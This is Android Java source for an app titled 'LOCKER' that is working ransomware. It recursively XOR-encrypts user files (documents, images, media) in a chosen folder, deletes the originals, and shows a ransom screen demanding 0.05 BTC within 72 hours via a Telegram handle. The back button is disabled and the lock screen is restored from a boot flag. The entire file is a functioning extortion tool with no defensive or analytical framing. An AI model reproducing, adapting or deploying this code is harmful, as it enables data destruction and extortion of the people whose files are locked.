package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.text.InputType;
import android.view.Gravity;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.documentfile.provider.DocumentFile;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;

public class MainActivity extends AppCompatActivity {

    private static final String PASS = "123";
    private static final String MARK = ".locked";
    private static final int REQ_PICK = 1001;
    private static final String PREFS = "locker_prefs";
    private static final String KEY_TREE = "tree_uri";
    private static final String KEY_LOCKED = "locked";

    private Uri treeUri;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);

        SharedPreferences sp = getSharedPreferences(PREFS, MODE_PRIVATE);
        String saved = sp.getString(KEY_TREE, null);
        if (saved != null) treeUri = Uri.parse(saved);

        boolean fromBoot = getIntent().getBooleanExtra("from_boot", false);
        boolean locked = sp.getBoolean(KEY_LOCKED, false);

        if (fromBoot || locked) {
            showLockScreen();
        } else {
            showSetupScreen();
        }
    }

    private void showSetupScreen() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER);
        root.setBackgroundColor(Color.parseColor("#0a0a0a"));
        root.setPadding(60, 60, 60, 60);

        TextView title = new TextView(this);
        title.setText("LOCKER");
        title.setTextColor(Color.parseColor("#ff3b3b"));
        title.setTextSize(26);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = 40;

        Button pick = new Button(this);
        pick.setText("Выбрать папку для шифрования");
        pick.setLayoutParams(lp);
        pick.setOnClickListener(v -> {
            Intent i = new Intent(Intent.ACTION_OPEN_DOCUMENT_TREE);
            startActivityForResult(i, REQ_PICK);
        });
        root.addView(pick);

        Button lock = new Button(this);
        lock.setText("Заблокировать сейчас");
        lock.setLayoutParams(lp);
        lock.setOnClickListener(v -> {
            if (treeUri == null) {
                Toast.makeText(this, "Сначала выбери папку", Toast.LENGTH_SHORT).show();
                return;
            }
            try {
                encryptTree(DocumentFile.fromTreeUri(this, treeUri));
                getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                        .putBoolean(KEY_LOCKED, true).apply();
            } catch (Exception e) {
                Toast.makeText(this, "Ошибка: " + e.getMessage(), Toast.LENGTH_LONG).show();
            }
            showLockScreen();
        });
        root.addView(lock);

        setContentView(root);
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        super.onActivityResult(req, res, data);
        if (req == REQ_PICK && res == Activity.RESULT_OK && data != null) {
            treeUri = data.getData();
            try {
                getContentResolver().takePersistableUriPermission(
                        treeUri,
                        Intent.FLAG_GRANT_READ_URI_PERMISSION
                                | Intent.FLAG_GRANT_WRITE_URI_PERMISSION);
                getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                        .putString(KEY_TREE, treeUri.toString()).apply();
                Toast.makeText(this, "Папка сохранена", Toast.LENGTH_SHORT).show();
            } catch (Exception e) {
                Toast.makeText(this, "Ошибка доступа: " + e.getMessage(), Toast.LENGTH_LONG).show();
            }
        }
    }

    private void showLockScreen() {
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER);
        root.setBackgroundColor(Color.parseColor("#0a0a0a"));
        root.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("YOUR FILES ARE LOCKED");
        title.setTextColor(Color.parseColor("#ff3b3b"));
        title.setTextSize(22);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        TextView info = new TextView(this);
        info.setText("\nКонтакт: @Gavonov\nСумма откупа: 0.05 BTC\nСрок: 72 часа\nСвязь: Telegram @Gavonov\n");
        info.setTextColor(Color.parseColor("#aaaaaa"));
        info.setTextSize(14);
        info.setGravity(Gravity.CENTER);
        root.addView(info);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = 30;

        EditText et = new EditText(this);
        et.setHint("Введите пароль");
        et.setHintTextColor(Color.parseColor("#555555"));
        et.setTextColor(Color.WHITE);
        et.setInputType(InputType.TYPE_CLASS_NUMBER | InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        et.setGravity(Gravity.CENTER);
        et.setLayoutParams(lp);
        root.addView(et);

        Button btn = new Button(this);
        btn.setText("Разблокировать");
        btn.setLayoutParams(lp);
        btn.setOnClickListener(v -> {
            if (PASS.equals(et.getText().toString().trim())) {
                try {
                    if (treeUri != null)
                        decryptAll(DocumentFile.fromTreeUri(this, treeUri));
                    getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                            .putBoolean(KEY_LOCKED, false).apply();
                    Toast.makeText(this, "Разблокировано", Toast.LENGTH_SHORT).show();
                    finishAffinity();
                } catch (Exception e) {
                    Toast.makeText(this, "Ошибка: " + e.getMessage(), Toast.LENGTH_LONG).show();
                }
            } else {
                et.setError("Неверный пароль");
            }
        });
        root.addView(btn);

        TextView footer = new TextView(this);
        footer.setText("\nDO NOT SHUT DOWN — YOUR KEY IS HELD BY @Gavonov");
        footer.setTextColor(Color.parseColor("#444444"));
        footer.setTextSize(10);
        footer.setGravity(Gravity.CENTER);
        root.addView(footer);

        setContentView(root);
    }

    @Override
    public void onBackPressed() {
    }

    private byte[] key() {
        byte[] k = new byte[32];
        byte[] p = PASS.getBytes();
        for (int i = 0; i < 32; i++) k[i] = (byte) (p[i % p.length] ^ (i * 31));
        return k;
    }

    private void xor(byte[] d, byte[] k) {
        for (int i = 0; i < d.length; i++) d[i] ^= k[i % k.length];
    }

    private byte[] readAll(Uri u) throws IOException {
        try (InputStream in = getContentResolver().openInputStream(u);
             ByteArrayOutputStream out = new ByteArrayOutputStream()) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            return out.toByteArray();
        }
    }

    private void writeAll(Uri u, byte[] data) throws IOException {
        try (OutputStream out = getContentResolver().openOutputStream(u)) {
            out.write(data);
        }
    }

    private boolean isTarget(String name) {
        if (name == null || !name.contains(".")) return false;
        String ext = name.substring(name.lastIndexOf('.')).toLowerCase();
        return ext.equals(".txt") || ext.equals(".jpg") || ext.equals(".png")
                || ext.equals(".pdf") || ext.equals(".doc") || ext.equals(".docx")
                || ext.equals(".mp4") || ext.equals(".mp3");
    }

    private void encryptTree(DocumentFile dir) throws IOException {
        for (DocumentFile f : dir.listFiles()) {
            if (f.isDirectory()) { encryptTree(f); continue; }
            String name = f.getName();
            if (!isTarget(name)) continue;
            byte[] data = readAll(f.getUri());
            xor(data, key());
            DocumentFile enc = dir.createFile("application/octet-stream", name + MARK);
            if (enc == null) continue;
            writeAll(enc.getUri(), data);
            f.delete();
        }
    }

    private void decryptAll(DocumentFile dir) throws IOException {
        for (DocumentFile f : dir.listFiles()) {
            if (f.isDirectory()) { decryptAll(f); continue; }
            String name = f.getName();
            if (name == null || !name.endsWith(MARK)) continue;
            byte[] data = readAll(f.getUri());
            xor(data, key());
            String orig = name.substring(0, name.length() - MARK.length());
            DocumentFile dec = dir.createFile("application/octet-stream", orig);
            if (dec != null) writeAll(dec.getUri(), data);
            f.delete();
        }
    }
}
